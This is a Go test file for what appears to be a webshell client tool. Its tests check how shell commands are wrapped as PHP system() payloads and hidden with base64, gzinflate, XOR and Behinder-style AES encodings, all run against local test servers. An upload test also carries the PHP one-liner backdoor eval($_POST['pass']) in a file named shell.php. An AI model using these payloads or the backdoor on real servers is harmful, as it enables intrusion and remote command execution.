package webshell

import (
	"bytes"
	"compress/flate"
	"context"
	"crypto/aes"
	"crypto/cipher"
	"encoding/base64"
	"io"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"
)

func TestExecRawProtocol(t *testing.T) {
	var gotParam, gotBody string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotBody = r.Header.Get("Content-Type")
		_ = r.ParseForm()
		gotParam = r.PostForm.Get("pass")
		_, _ = io.WriteString(w, "raw-ok")
	}))
	defer srv.Close()

	c := NewClient(5*time.Second, false)
	out, err := c.Exec(context.Background(), RequestSpec{URL: srv.URL, Protocol: ProtoRaw, Param: "pass", ExecTemplate: DefaultExecTemplate(LangPHP)}, "whoami")
	if err != nil {
		t.Fatalf("Exec raw: %v", err)
	}
	if out != "raw-ok" {
		t.Errorf("output = %q", out)
	}
	if !strings.Contains(gotBody, "application/x-www-form-urlencoded") {
		t.Errorf("content type = %q", gotBody)
	}
	want := `@system(base64_decode('` + base64.StdEncoding.EncodeToString([]byte("whoami")) + `'));`
	if gotParam != want {
		t.Errorf("param = %q, want %q", gotParam, want)
	}
}

func TestExecBase64Protocol(t *testing.T) {
	var got string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_ = r.ParseForm()
		got = r.PostForm.Get("x")
		_, _ = io.WriteString(w, "ok")
	}))
	defer srv.Close()

	c := NewClient(0, false)
	if _, err := c.Exec(context.Background(), RequestSpec{URL: srv.URL, Protocol: ProtoBase64, Param: "x"}, "id"); err != nil {
		t.Fatalf("Exec base64: %v", err)
	}
	code, err := base64.StdEncoding.DecodeString(got)
	if err != nil {
		t.Fatalf("param is not base64: %v", err)
	}
	if want := `@system(base64_decode('` + base64.StdEncoding.EncodeToString([]byte("id")) + `'));`; string(code) != want {
		t.Errorf("code = %q, want %q", code, want)
	}
}

func TestExecGzinflateProtocol(t *testing.T) {
	var got string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_ = r.ParseForm()
		got = r.PostForm.Get("pass")
		_, _ = io.WriteString(w, "ok")
	}))
	defer srv.Close()

	c := NewClient(0, false)
	if _, err := c.Exec(context.Background(), RequestSpec{URL: srv.URL, Protocol: ProtoGzinflate}, "uname -a"); err != nil {
		t.Fatalf("Exec gzinflate: %v", err)
	}
	compressed, err := base64.StdEncoding.DecodeString(got)
	if err != nil {
		t.Fatalf("param is not base64: %v", err)
	}
	zr := flate.NewReader(bytes.NewReader(compressed))
	defer zr.Close()
	code, err := io.ReadAll(zr)
	if err != nil {
		t.Fatalf("inflate: %v", err)
	}
	want := `@system(base64_decode('` + base64.StdEncoding.EncodeToString([]byte("uname -a")) + `'));`
	if string(code) != want {
		t.Errorf("code = %q, want %q", code, want)
	}
}

func TestExecXORProtocol(t *testing.T) {
	var got string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_ = r.ParseForm()
		got = r.PostForm.Get("pass")
		_, _ = io.WriteString(w, "ok")
	}))
	defer srv.Close()

	key := "0123456789abcdef"
	c := NewClient(0, false)
	if _, err := c.Exec(context.Background(), RequestSpec{URL: srv.URL, Protocol: ProtoXOR, Key: key}, "echo hi"); err != nil {
		t.Fatalf("Exec xor: %v", err)
	}
	raw, err := base64.StdEncoding.DecodeString(got)
	if err != nil {
		t.Fatalf("param is not base64: %v", err)
	}
	decoded := make([]byte, len(raw))
	for i := range raw {
		decoded[i] = raw[i] ^ key[(i+1)&15]
	}
	want := `@system(base64_decode('` + base64.StdEncoding.EncodeToString([]byte("echo hi")) + `'));`
	if string(decoded) != want {
		t.Errorf("decoded = %q, want %q", decoded, want)
	}
}

func TestExecBehinderProtocol(t *testing.T) {
	var gotBody, gotCT string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotCT = r.Header.Get("Content-Type")
		b, _ := io.ReadAll(r.Body)
		gotBody = string(b)
		_, _ = io.WriteString(w, "behinder-ok")
	}))
	defer srv.Close()

	key := "0123456789abcdef"
	c := NewClient(0, false)
	out, err := c.Exec(context.Background(), RequestSpec{URL: srv.URL, Protocol: ProtoBehinder, Key: key}, "whoami")
	if err != nil {
		t.Fatalf("Exec behinder: %v", err)
	}
	if out != "behinder-ok" {
		t.Errorf("output = %q", out)
	}
	if gotCT != "application/octet-stream" {
		t.Errorf("content type = %q", gotCT)
	}
	raw, err := base64.StdEncoding.DecodeString(gotBody)
	if err != nil {
		t.Fatalf("body is not base64: %v", err)
	}
	block, err := aes.NewCipher([]byte(key))
	if err != nil {
		t.Fatal(err)
	}
	plain := make([]byte, len(raw))
	cipher.NewCBCDecrypter(block, make([]byte, aes.BlockSize)).CryptBlocks(plain, raw)
	pad := int(plain[len(plain)-1])
	if pad < 1 || pad > aes.BlockSize {
		t.Fatalf("bad padding byte %d", pad)
	}
	plain = plain[:len(plain)-pad]
	want := "assert|" + `@system(base64_decode('` + base64.StdEncoding.EncodeToString([]byte("whoami")) + `'));`
	if string(plain) != want {
		t.Errorf("plain = %q, want %q", plain, want)
	}
}

func TestExecCmdProtocolAndGET(t *testing.T) {
	var gotMethod, gotParam string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotMethod = r.Method
		gotParam = r.URL.Query().Get("cmd")
		_, _ = io.WriteString(w, "uid=0")
	}))
	defer srv.Close()

	c := NewClient(0, false)
	out, err := c.Exec(context.Background(), RequestSpec{URL: srv.URL + "/shell.jsp", Method: "GET", Protocol: ProtoCmd, Param: "cmd"}, "id")
	if err != nil {
		t.Fatalf("Exec cmd GET: %v", err)
	}
	if gotMethod != "GET" || gotParam != "id" || out != "uid=0" {
		t.Errorf("method=%q param=%q out=%q", gotMethod, gotParam, out)
	}

	var gotForm string
	srvPost := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_ = r.ParseForm()
		gotForm = r.PostForm.Get("cmd")
		_, _ = io.WriteString(w, "x")
	}))
	defer srvPost.Close()
	if _, err := c.Exec(context.Background(), RequestSpec{URL: srvPost.URL, Protocol: ProtoCmd, Param: "cmd"}, "whoami"); err != nil {
		t.Fatalf("Exec cmd POST: %v", err)
	}
	if gotForm != "whoami" {
		t.Errorf("form = %q", gotForm)
	}
}

func TestExecCustomTemplatesAndHeaders(t *testing.T) {
	var gotHeader, gotParam string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotHeader = r.Header.Get("X-Test")
		_ = r.ParseForm()
		gotParam = r.PostForm.Get("p")
		_, _ = io.WriteString(w, "ok")
	}))
	defer srv.Close()

	tmpl := `X={{b64}};C={{cmd}};J={{js}};A={{cmd_asp}}`
	c := NewClient(time.Second, false)
	if _, err := c.Exec(context.Background(), RequestSpec{URL: srv.URL, Protocol: ProtoRaw, Param: "p", ExecTemplate: tmpl, Headers: map[string]string{"X-Test": "1"}}, `a"b\c`); err != nil {
		t.Fatalf("Exec custom: %v", err)
	}
	if gotHeader != "1" {
		t.Errorf("header = %q", gotHeader)
	}
	want := `X=` + base64.StdEncoding.EncodeToString([]byte(`a"b\c`)) + `;C=a"b\c;J=a\"b\\c;A=a""b\c`
	if gotParam != want {
		t.Errorf("param = %q\n want = %q", gotParam, want)
	}
}

func TestExecErrors(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if strings.HasSuffix(r.URL.Path, "/fail") {
			w.WriteHeader(http.StatusInternalServerError)
			_, _ = io.WriteString(w, "boom-detail")
			return
		}
		_, _ = io.WriteString(w, "not the marker")
	}))
	defer srv.Close()

	c := NewClient(0, false)
	if _, err := c.Exec(context.Background(), RequestSpec{URL: srv.URL + "/fail", Protocol: ProtoRaw}, "id"); err == nil || !strings.Contains(err.Error(), "http 500") || !strings.Contains(err.Error(), "boom-detail") {
		t.Errorf("expected http 500 error with body, got %v", err)
	}
	if _, err := c.Exec(context.Background(), RequestSpec{URL: srv.URL, Protocol: "unknown"}, "id"); err == nil {
		t.Error("expected unsupported protocol error")
	}
	if _, err := c.Exec(context.Background(), RequestSpec{URL: "", Protocol: ProtoRaw}, "id"); err == nil {
		t.Error("expected empty url error")
	}

	if _, err := c.Ping(context.Background(), RequestSpec{URL: srv.URL, Protocol: ProtoRaw}); err == nil {
		t.Error("expected ping marker failure")
	}

	echo := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.WriteString(w, "webshell_ping_ok\n")
	}))
	defer echo.Close()
	if out, err := c.Ping(context.Background(), RequestSpec{URL: echo.URL, Protocol: ProtoRaw}); err != nil || !strings.Contains(out, "webshell_ping_ok") {
		t.Errorf("Ping success case: out=%q err=%v", out, err)
	}
}

func TestUploadMultipart(t *testing.T) {
	var gotField, gotFilename, gotContent, gotExtra string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mr, err := r.MultipartReader()
		if err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)
			return
		}
		for {
			p, err := mr.NextPart()
			if err == io.EOF {
				break
			}
			if err != nil {
				http.Error(w, err.Error(), http.StatusBadRequest)
				return
			}
			data, _ := io.ReadAll(p)
			switch p.FormName() {
			case "file":
				gotField = p.FormName()
				gotFilename = p.FileName()
				gotContent = string(data)
			default:
				gotExtra = p.FormName() + "=" + string(data)
			}
		}
		_, _ = io.WriteString(w, "uploaded")
	}))
	defer srv.Close()

	res, err := Upload(context.Background(), UploadRequest{
		URL: srv.URL, Field: "file", Filename: "shell.php", Content: []byte("<?php eval($_POST['pass']);?>"),
		Fields: map[string]string{"note": "x"},
	})
	if err != nil {
		t.Fatalf("Upload: %v", err)
	}
	if res.Status != 200 || res.Body != "uploaded" {
		t.Errorf("upload result = %+v", res)
	}
	if gotField != "file" || gotFilename != "shell.php" || !strings.Contains(gotContent, "eval") || gotExtra != "note=x" {
		t.Errorf("multipart fields: field=%q filename=%q content=%q extra=%q", gotField, gotFilename, gotContent, gotExtra)
	}

	deny := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusForbidden)
		_, _ = io.WriteString(w, "blocked")
	}))
	defer deny.Close()
	res, err = Upload(context.Background(), UploadRequest{URL: deny.URL, Filename: "a.php", Content: []byte("x")})
	if err != nil {
		t.Fatalf("Upload non-2xx should return result: %v", err)
	}
	if res.Status != 403 || res.Body != "blocked" {
		t.Errorf("non-2xx result = %+v", res)
	}
	if _, err := Upload(context.Background(), UploadRequest{URL: ""}); err == nil {
		t.Error("expected empty url error")
	}
}

func TestMultipartFormContentTypeSanity(t *testing.T) {
	var buf bytes.Buffer
	mw := multipart.NewWriter(&buf)
	_, _ = mw.CreateFormFile("file", "a.php")
	_ = mw.Close()
	if !strings.HasPrefix(mw.FormDataContentType(), "multipart/form-data; boundary=") {
		t.Errorf("unexpected content type %q", mw.FormDataContentType())
	}
}
